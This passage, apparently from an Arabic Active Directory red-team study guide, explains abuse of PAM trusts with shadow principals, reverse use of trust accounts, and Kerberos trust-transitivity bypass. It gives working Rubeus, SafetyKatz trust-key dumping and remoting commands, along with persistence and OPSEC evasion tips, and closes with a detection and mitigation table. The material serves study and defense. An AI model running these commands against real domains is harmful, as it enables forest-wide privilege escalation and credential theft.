![PAM Trust – Shadow Principals](images/diag-pam-trust.png)
*(1) trust بـ `ForestTransitive` ومن غير `SIDFilteringQuarantined` = PAM ← (2) `msDS-ShadowPrincipalSid` = SID الـ Enterprise Admins في الـ production ← (3) عضو في الـ shadow principal ← (4-5) `Enter-PSSession` على `production-dc` = **EA في الـ production**.*

📌 **الصورة الكاملة (Microsoft + labofapenetrationtester):**
- عندك **Production / User forests** عادية، و **Bastion (Red / Administration) forest** معزولة فيها الأدمنز والـ assets الحساسة. **PAM** اتقدّم في **Server 2016** عشان يقلّل سرقة الـ credentials (PtH و phishing).
- عايز تدير الـ production **من غير**: ما تعدّل جروب Administrators هناك، أو تغيّر الـ ACLs هناك، أو يعمل الأدمنز **interactive logon** على أجهزة الـ production (فالـ credentials بتاعتهم ماتتعرضش).
- الحل: **Shadow Security Principals**: objects من class `msDS-ShadowPrincipal` في `CN=Shadow Principal Configuration,CN=Services,CN=Configuration` في الـ **bastion**، كل واحد فيه:

| Attribute | معناه |
|---|---|
| `Name` | اسم الـ Shadow Principal |
| `member` | يوزرز الـ **bastion** المربوطين بيه |
| `msDS-ShadowPrincipalSid` | الـ SID اللي بيمثّله في الـ **production** (مثلًا Enterprise Admins `-519`) |

- **Temporary Group Membership:** عضوية بـ **TTL**؛ لما تخلص، الـ TGT بتاع اليوزر بيبطل.
- الـ PAM trust **one-way** (الـ production بتثق في الـ bastion)، وعليه **`/EnableSIDHistory:yes`** (يسمح بحقن SIDs الـ production في تذاكر الـ bastion) و **`/EnablePIMTrust:yes`** (يسمح حتى بالـ SIDs العالية زي EA ← بيتعدّى الـ SID filtering التلقائي). من ناحية الـ bastion هتلاقي `ForestTransitive = True` و `SIDFilteringQuarantined = False`.

```powershell
# من techcorp-dc: الـ trusts + هل ليا وصول للـ bastion؟
Get-ADTrust -Filter *
Get-ADObject -Filter {objectClass -eq "foreignSecurityPrincipal"} -Server bastion.local

# على bastion-dc: فيه PAM trust؟ (ForestTransitive + مش Quarantined)
$bastiondc = New-PSSession bastion-dc.bastion.local
Invoke-Command -ScriptBlock {Get-ADTrust -Filter {(ForestTransitive -eq $True) -and (SIDFilteringQuarantined -eq $False)}} -Session $bastiondc

# مين أعضاء الـ Shadow Principals؟
Invoke-Command -ScriptBlock {Get-ADObject -SearchBase ("CN=Shadow Principal Configuration,CN=Services," + (Get-ADRootDSE).configurationNamingContext) -Filter * -Properties * | select Name,member,msDS-ShadowPrincipalSid | fl} -Session $bastiondc

# كعضو في الـ Shadow Principal: ادخل الـ production مباشرة
Enter-PSSession 192.168.102.1 -Authentication NegotiateWithImplicitCredential
```

```powershell
# كعضو في الـ Shadow Principal (Administrator بتاع bastion): TGT في process جديد
Rubeus.exe asktgt /domain:bastion.local /user:administrator /aes256:<AES256> /dc:bastion-dc.bastion.local /createnetonly:C:\Windows\System32\cmd.exe /show /ptt
ls \\production-dc.production.local\C$
# طريقة اللاب (لو الـ trust مش عليه AES): TrustedHosts ← بعدها Enter-PSSession بالـ IP و NegotiateWithImplicitCredential (فوق)
Set-Item WSMan:\localhost\Client\TrustedHosts * -Force
```

📌 **الشرح:**
- PowerShell Remoting و WMI بيشتغلوا بالـ **implicit credentials**. الـ **RDP** محتاج credentials صريحة.
- **Persistence (labofapenetrationtester):** ضيف يوزر لـ `member` بتاع الـ Shadow Principal، أو ادّي يوزر **Read Members + Write Members** على الـ object بس (أهدى).
- **الكشف:** الـ bastion **مالوش logging افتراضي** لتغييرات عضوية الـ Shadow Principals أو الـ ACLs بتاعتها. في الـ production هتشوف 4624 و 4672 و 4634 بس، وشكلها زي إدارة عادية.

---

# 7️⃣ Trusting ← Trusted بحساب الـ Trust (عكس الاتجاه)

📌 **الفكرة:** حساب الـ trust بتاع الدومين **الـ trusting** (مثلًا `PRODUCTION$`) هو **عضو في Domain Users** في الدومين الـ **trusted** — وده **إعداد افتراضي**. يعني لو معاك الـ trust key تقدر تاخد **TGT كـ Domain User** في الـ forest التانية — **عكس اتجاه الـ access الطبيعي**.

**Domain User في الـ forest التانية يقدر:** Enumeration، إنشاء DNS records، إضافة أجهزة للدومين، استغلال certificate templates ضعيفة، Kerberoasting / AS-REP Roasting...

![Trusting ← Trusted بحساب الـ trust](images/diag-trust-account.png)
*(1) `lsadump::trust /patch` على DC الـ trusting ← مفتاح الـ [Out] ← (2-3) TGT كـ `PRODUCTION$` في `bastion.local` (عضو في Domain Users) ← (4) كل اللي يقدر يعمله domain user: enumeration و SYSVOL و DNS و Kerberoast و templates.*

```powershell
SafetyKatz.exe "lsadump::trust /patch" "exit"       # على production-dc: المفتاح [Out] لـ bastion
Rubeus.exe asktgt /user:PRODUCTION$ /domain:BASTION.LOCAL /aes256:<aes256 key> /dc:Bastion-DC.BASTION.LOCAL /ptt
ls \\bastion-dc.bastion.local\SYSVOL
```

---

# 8️⃣ استغلال الـ Trust Transitivity

📌 **الفكرة:** الـ **external trust bidirectional non-transitive** المفروض ميسمحش لـ `eu.local` يوصل لـ `techcorp.local` (الـ root). بس الـ referral TGTs متشفّرة بالـ trust keys اللي موجودة على DCs الطرفين ← تقدر "**تنزل**" في `us.techcorp.local` كخدمة (service realm) وتاخد **TGT محلي** هناك، وبعدين تستخدمه للـ trust التاني (child ↔ root – transitive).

```powershell
# 1) TGT لـ eu\administrator
Rubeus.exe asktgt /user:Administrator /domain:eu.local /aes256:<AES> /nowrap
# 2) referral TGT لـ us.techcorp.local (الـ external trust)
Rubeus.exe asktgs /service:krbtgt/us.techcorp.local /dc:eu-dc.eu.local /nowrap /ticket:<TGT>
# 3) "local" TGT في us.techcorp.local (service realm = us.techcorp.local)
Rubeus.exe asktgs /service:krbtgt/us.techcorp.local /dc:us-dc.us.techcorp.local /targetdomain:us.techcorp.local /nowrap /ticket:<referral TGT>
# 4) referral TGT لـ techcorp.local (child ← root)
Rubeus.exe asktgs /service:krbtgt/techcorp.local /dc:us-dc.us.techcorp.local /targetdomain:us.techcorp.local /nowrap /ticket:<local TGT>
# 5) TGS لأي خدمة في الـ root
Rubeus.exe asktgs /service:cifs/techcorp-dc.techcorp.local /dc:techcorp-dc.techcorp.local /nowrap /ptt /ticket:<referral TGT>
```

🕵️ **OPSEC:** 🟢 / 🟡 كلها طلبات Kerberos **حقيقية** (مفيش تزوير) — صعبة الكشف.

---

# 🛡️ الكشف والحماية

| الهجوم | الكشف | الحماية |
|---|---|---|
| **SID History (child → root)** | MDI "Suspicious SID History"، 4769 بـ ExtraSids غريبة | اعتبر **كل DCs الـ forest = Tier 0**، الـ forest هو الـ boundary |
| **Trust key abuse** | استخراج TDO / `lsadump::trust`، referral TGTs غريبة | دوّر مفاتيح الـ trusts، راقب DCSync على حسابات `$` الـ trust |
| **External / Forest trusts** | SIDs من forest تانية في PACs | سيب **SID Filtering** شغال (ماتفعّلش `/enablesidhistory`)، **Selective Authentication** |
| **Cross-forest RBCD** | 4741 (جهاز جديد بحساب trust)، 5136 | `MachineAccountQuota = 0`، راجع ACLs اللي فيها SIDs خارجية |
| **FSPs / ACLs** | — (enumeration) | نضّف الـ FSPs والـ ACLs الخارجية دوريًا |
| **PAM trust** | logons من Shadow Principals | احمِ الـ Bastion كـ Tier-0 فعلًا، راقب عضوية Shadow Principals |
| **Trust account** | logons بحساب `TRUSTING$` | Selective Authentication على الـ trust |

| **Unconstrained + coercion عبر forest** (harmj0y) | TGT لحساب DC من forest تانية على سيرفر Unconstrained | `netdom trust ... /EnableTGTDelegation:No` (مقفول افتراضيًا من تحديثات يوليو 2019 – KB4490425؛ بيتفتح بالـ flag `0x800`)، **Selective Authentication**، اقفل Spooler على الـ DCs |
| **Cross-forest AD CS** | 4886/4887 بـ UPN مختلف عن الطالب | راجع الـ templates على أي CA متوثّق فيه من forests تانية، strong mapping (KB5014754) |
| **Forest trust transitivity bypass** | Event 4675 | الـ patch بتاع فبراير 2020 (CVE-2020-0665) |

---

# 📚 المراجع

- [HackTricks – SID-History Injection](https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/sid-history-injection.html)
- [HackTricks – External Forest Domain (One-Way)](https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/external-forest-domain-oneway-inbound.html)
- [The Hacker Recipes – Trusts](https://www.thehacker.recipes/ad/movement/trusts/)
- [Microsoft – MS-PAC SID Filtering and Claims Transformation](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-pac/55fc19f2-55ba-4251-8a6a-103dd7c66280)
- [Microsoft – Privileged Access Management for AD DS (PAM / Shadow Principals)](https://learn.microsoft.com/en-us/microsoft-identity-manager/pam/privileged-identity-management-for-active-directory-domain-services)

- [dirkjanm – Forest trusts part 1: how does SID filtering work](https://dirkjanm.io/active-directory-forest-trusts-part-one-how-does-sid-filtering-work/)
- [dirkjanm – Forest trusts part 2: trust transitivity and a trust bypass (CVE-2020-0665)](https://dirkjanm.io/active-directory-forest-trusts-part-two-trust-transitivity/)
- [harmj0y – A Guide to Attacking Domain Trusts](https://blog.harmj0y.net/redteaming/a-guide-to-attacking-domain-trusts/)
- [harmj0y – Not A Security Boundary: Breaking Forest Trusts](https://blog.harmj0y.net/redteaming/not-a-security-boundary-breaking-forest-trusts/)
- [labofapenetrationtester – How NOT to use the PAM trust](https://www.labofapenetrationtester.com/2019/04/abusing-PAM.html)
- [Microsoft – MS-ADTS trustAttributes](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/e9a2d23c-c31e-4a6f-88a0-6646fdb51a3c)
- [Microsoft – Foreign Security Principals (MS-ADTS)](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/5aa09c90-c5db-4e97-98d0-b7cdd6bc1bfe)
- [DeepHacking – Active Directory Groups](https://blog.deephacking.tech/en/posts/active-directory-groups/)
- [TheITBros – Active Directory Groups](https://theitbros.com/active-directory-groups/)

